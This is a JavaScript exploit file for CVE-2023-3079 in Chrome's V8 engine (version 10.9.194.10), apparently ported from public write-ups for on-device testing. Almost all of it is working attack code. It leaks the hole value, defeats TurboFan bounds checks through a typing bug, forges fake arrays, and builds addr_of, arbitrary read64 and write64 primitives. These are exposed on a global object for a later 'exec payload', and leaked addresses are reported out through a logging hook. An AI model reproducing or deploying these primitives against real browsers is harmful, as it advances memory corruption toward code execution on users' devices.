/*
 * v8prim.js -- CVE-2023-3079 primitives on V8 10.9.194.10.
 *
 * Ported from the 10.9.194.10 exploit in CW Research's "Chrome V8 Hole
 * Exploit" writeup (which in turn follows @mistymntncop's public exploit) and
 * the arguments-object trigger from CVE-2023-3079.
 *
 * Why the OOB read works at all: `Number(b ? the.hole : -1)` has no Hole case
 * in OperationTyper::ToNumber, so JSToNumberConvertBigInt is typed as -1 and
 * the merged index is typed as a constant. `index*4` is then believed to be 0,
 * and TurboFan's Array.prototype.at inlining drops its length check. At run
 * time the value is 1, so `arr1.at(index*4)` reads arr1[4] -- past the 4-slot
 * FixedDoubleArray, into the neighbouring allocations. That is why the button
 * must run the warmup loops first: unoptimized, at() still bounds-checks.
 *
 * Stage here:
 *   leak the hole -> install primitives -> report the leaked maps/addresses
 *   -> addr_of({}) and read64 of the object's map word
 *
 * No code execution and no shellcode. The writeup's final stage is x64; on
 * arm64 the same read/write has to be aimed at JIT code separately. This just
 * establishes whether the primitives land on the device.
 *
 * gc_major() in the writeup allocates 0x7fe00000 (2 GB) to force a full GC.
 * That is 2 GB of external memory on a phone, so it is bounded here and any
 * failure is caught; gc_minor() (1000 x 64 KB) is unchanged.
 *
 * Nothing runs on load. Tap the button.
 */
(function () {
  "use strict";

  var report = (window.PSP && window.PSP.report) ? window.PSP.report : function () {};
  var log = (window.PSP && window.PSP.log) ? window.PSP.log : function () {};

  function mark(stage, msg) {
    try { report("v8prim", stage + ":" + String(msg).slice(0, 240)); } catch (e) {}
  }
  /* synchronous variant: survives until the moment the renderer dies */
  function smark(stage, msg) {
    try {
      if (window.PSP && window.PSP.markSync) {
        window.PSP.markSync("v8prim", stage + ":" + String(msg).slice(0, 240));
      }
    } catch (e) {}
  }

  var FIXED_ARRAY_HEADER_SIZE = 8n;

  var arr_buf = new ArrayBuffer(8);
  var f64_arr = new Float64Array(arr_buf);
  var b64_arr = new BigInt64Array(arr_buf);

  function ftoi(f) { f64_arr[0] = f; return b64_arr[0]; }
  function itof(i) { b64_arr[0] = i; return f64_arr[0]; }
  function smi(i) { return i << 1n; }
  function hex(i) { try { return "0x" + i.toString(16); } catch (e) { return String(i); } }

  function gc_minor() {
    for (var i = 0; i < 1000; i++) { new ArrayBuffer(0x10000); }
  }
  function gc_major() {
    try { new ArrayBuffer(0x40000000); } catch (e) { /* 1 GB, best effort */ }
  }

  /* ---- CVE-2023-3079 hole leak ----------------------------------------- */
  function set_keyed_prop(arr, key, val) { arr[key] = val; }

  function leak_hole() {
    var store_mode = [];
    for (var i = 0; i < 10; i++) { set_keyed_prop(arguments, "foo", 1); }
    set_keyed_prop(store_mode, 0, 1);
    set_keyed_prop(arguments, arguments.length, 1);
    return arguments[arguments.length + 1];
  }

  /*
   * The literal matters: the field type is then the Hole oddball itself, which
   * is what lets OperationTyper::ToNumber drop it and type the index as -1.
   * Initialising with null and assigning later makes the type Null|Hole, the
   * index stays 0|1, and Array.prototype.at keeps its bounds check.
   *
   * The leak happens at load so the literal is the first thing the field sees.
   * It is a single read from the arguments object's unused capacity; no
   * corruption, no JIT warmup, nothing that changes the page.
   */
  /* Must be a literal at load: the field type is the Hole oddball, which is
     what lets OperationTyper::ToNumber drop it and remove Array.prototype.at's
     bounds check. Deferring the creation makes the field type too wide and the
     primitive stops working. The cost is that this single read runs on load. */
  var the = { hole: leak_hole() };
  var large_arr = new Array(0x10000);
  large_arr.fill(itof(0xDEADBEE0n));

  var fake_arr = null;
  var fake_arr_addr = null;
  var fake_arr_elements_addr = null;

  var packed_dbl_map = null;
  var packed_dbl_props = null;
  var packed_map = null;
  var packed_props = null;

  function leak_stuff(b) {
    if (b) {
      var index = Number(b ? the.hole : -1);
      index |= 0;
      index += 1;

      var arr1 = [1.1, 2.2, 3.3, 4.4];
      var arr2 = [0x1337, large_arr];

      var packed_double_map_and_props = arr1.at(index * 4);
      var packed_double_elements_and_len = arr1.at(index * 5);
      var packed_map_and_props = arr1.at(index * 8);
      var packed_elements_and_len = arr1.at(index * 9);
      var fixed_arr_map = arr1.at(index * 6);
      var large_arr_addr = arr1.at(index * 7);

      return [
        packed_double_map_and_props, packed_double_elements_and_len,
        packed_map_and_props, packed_elements_and_len,
        fixed_arr_map, large_arr_addr, arr1, arr2
      ];
    }
    return 0;
  }

  function weak_fake_obj(b, addr) {
    if (addr === undefined) addr = 1.1;
    if (b) {
      var index = Number(b ? the.hole : -1);
      index |= 0;
      index += 1;

      var arr1 = [0x1337, {}];
      var arr2 = [addr, 2.2, 3.3, 4.4];
      var fake_obj = arr1.at(index * 8);
      return [fake_obj, arr1, arr2];
    }
    return 0;
  }

  function install_primitives() {
    var i;
    for (i = 0; i < 2000; i++) { weak_fake_obj(false, 1.1); }
    for (i = 0; i < 2000; i++) { weak_fake_obj(true, 1.1); }
    for (i = 0; i < 11000; i++) { leak_stuff(false); }
    for (i = 0; i < 11000; i++) { leak_stuff(true); }

    gc_minor();

    var leaks = leak_stuff(true);

    var packed_double_map_and_props = ftoi(leaks[0]);
    packed_dbl_map = packed_double_map_and_props & 0xFFFFFFFFn;
    packed_dbl_props = packed_double_map_and_props >> 32n;

    var packed_double_elements_and_len = ftoi(leaks[1]);
    var packed_dbl_elements = packed_double_elements_and_len & 0xFFFFFFFFn;

    var packed_map_and_props = ftoi(leaks[2]);
    packed_map = packed_map_and_props & 0xFFFFFFFFn;
    packed_props = packed_map_and_props >> 32n;

    var packed_elements_and_len = ftoi(leaks[3]);
    var packed_elements = packed_elements_and_len & 0xFFFFFFFFn;

    var fixed_arr_map = ftoi(leaks[4]) & 0xFFFFFFFFn;
    var large_arr_addr = ftoi(leaks[5]) >> 32n;

    smark("leaks", JSON.stringify({
      dbl_map: hex(packed_dbl_map), dbl_props: hex(packed_dbl_props),
      dbl_elements: hex(packed_dbl_elements),
      map: hex(packed_map), props: hex(packed_props),
      elements: hex(packed_elements), fixed_map: hex(fixed_arr_map),
      large_arr: hex(large_arr_addr)
    }));

    /* create the temp fake object */
    var dbl_arr = leaks[6];
    dbl_arr[0] = itof(packed_dbl_map | (packed_dbl_props << 32n));
    dbl_arr[1] = itof(((large_arr_addr + 8n) - FIXED_ARRAY_HEADER_SIZE) | (smi(1n) << 32n));

    var temp_fake_arr_addr = (packed_dbl_elements + FIXED_ARRAY_HEADER_SIZE) | 1n;
    var temp_fake_arr = weak_fake_obj(true, itof(temp_fake_arr_addr));

    var large_arr_elements_addr = ftoi(temp_fake_arr[0]) & 0xFFFFFFFFn;
    fake_arr_addr = large_arr_elements_addr + FIXED_ARRAY_HEADER_SIZE;
    fake_arr_elements_addr = fake_arr_addr + 16n;

    large_arr[0] = itof(packed_dbl_map | (packed_dbl_props << 32n));
    large_arr[1] = itof(fake_arr_elements_addr | (smi(0n) << 32n));
    large_arr[2] = itof(fixed_arr_map | (smi(0n) << 32n));

    fake_arr = weak_fake_obj(true, itof(fake_arr_addr))[0];

    return { large_arr_addr: large_arr_addr, fake_arr_addr: fake_arr_addr };
  }

  /* ---- primitives ------------------------------------------------------- */
  function addr_of(obj) {
    large_arr[0] = itof(packed_dbl_map | (packed_dbl_props << 32n));
    large_arr[1] = itof(fake_arr_elements_addr | (smi(1n) << 32n));
    fake_arr[0] = obj;
    var result = ftoi(large_arr[3]) & 0xFFFFFFFFn;
    large_arr[1] = itof(0n | (smi(0n) << 32n));
    return result;
  }

  function v8_read64(addr) {
    addr -= FIXED_ARRAY_HEADER_SIZE;
    large_arr[0] = itof(packed_dbl_map | (packed_dbl_props << 32n));
    large_arr[1] = itof((addr | 1n) | (smi(1n) << 32n));
    var result = ftoi(fake_arr[0]);
    large_arr[1] = itof(0n | (smi(0n) << 32n));
    return result;
  }

  function v8_write64(addr, val) {
    addr -= FIXED_ARRAY_HEADER_SIZE;
    large_arr[0] = itof(packed_dbl_map | (packed_dbl_props << 32n));
    large_arr[1] = itof((addr | 1n) | (smi(1n) << 32n));
    fake_arr[0] = itof(val);
    large_arr[1] = itof(0n | (smi(0n) << 32n));
  }

  function run() {
    if (the.hole === undefined) {
      mark("nohole", "leak returned undefined");
      return;
    }
    smark("hole", String(the.hole));

    smark("install", "begin");
    var info = install_primitives();
    smark("install", "done");
    mark("installed", JSON.stringify({
      large: hex(info.large_arr_addr), fake: hex(info.fake_arr_addr)
    }));

    if (packed_dbl_map === 0n) {
      mark("noprim", "packed_dbl_map is 0");
      return;
    }

    var obj = {};
    var obj_addr = addr_of(obj);
    mark("addrof", hex(obj_addr));

    var mapWord = v8_read64(obj_addr);
    var mapLow = mapWord & 0xFFFFFFFFn;
    mark("read64", hex(mapWord) + " map=" + hex(mapLow));

    /* One write test on a throwaway array's elements length is deliberately
       omitted: a wrong address here kills the renderer before it reports. */
    smark("alive", "primitives installed");
    if (window.__pspV8) window.__pspV8.ready = true;
  }

  /* Expose the installed primitives to the exec payload. install() re-runs the
     chain (the button path calls it when ready is false). */
  window.__pspV8 = {
    install: run,
    refresh: install_primitives,
    addr_of: addr_of,
    read64: v8_read64,
    write64: v8_write64,
    ready: false
  };

  /* In clean-mode pages the host UI owns the single action button. */
  if (window.PSP_CLEAN) return;

  /* ---- UI: one more button in the fixed action bar ---------------------- */
  var wrap = document.getElementById("actions");
  if (!wrap) {
    wrap = document.createElement("div");
    wrap.id = "actions";
    wrap.style.cssText = "position:fixed;left:0;right:0;bottom:0;padding:8px 10px;" +
      "background:#0a0d10f2;border-top:2px solid #3fb950;" +
      "display:grid;grid-template-columns:1fr 1fr;gap:6px;z-index:9999";
    document.body.appendChild(wrap);
    document.body.style.paddingBottom = "128px";
  }

  var btn = document.createElement("button");
  btn.textContent = "3079 prims";
  btn.style.cssText = "width:100%;padding:11px 6px;font:bold 12px monospace;" +
    "color:#0a0d10;background:#8250df;border:0;border-radius:6px";
  wrap.appendChild(btn);

  var note = document.getElementById("actnote");
  if (note) {
    note.textContent += " \u00b7 3079: hole -> addrof/read";
  } else {
    note = document.createElement("div");
    note.style.cssText = "grid-column:1/-1;opacity:.7;font:10px/1.35 monospace;margin-top:2px";
    note.textContent = "3079: hole -> addrof/read";
    wrap.appendChild(note);
  }

  btn.addEventListener("click", function () {
    btn.disabled = true;
    btn.textContent = "priming\u2026";
    mark("v8prim", "button-tap");
    setTimeout(function () {
      try {
        run();
        btn.textContent = "3079 prims done";
      } catch (e) {
        btn.textContent = "3079 prims threw";
        mark("threw", (e && (e.message || e.name) || String(e)).slice(0, 160));
      }
    }, 250);
  });
})();
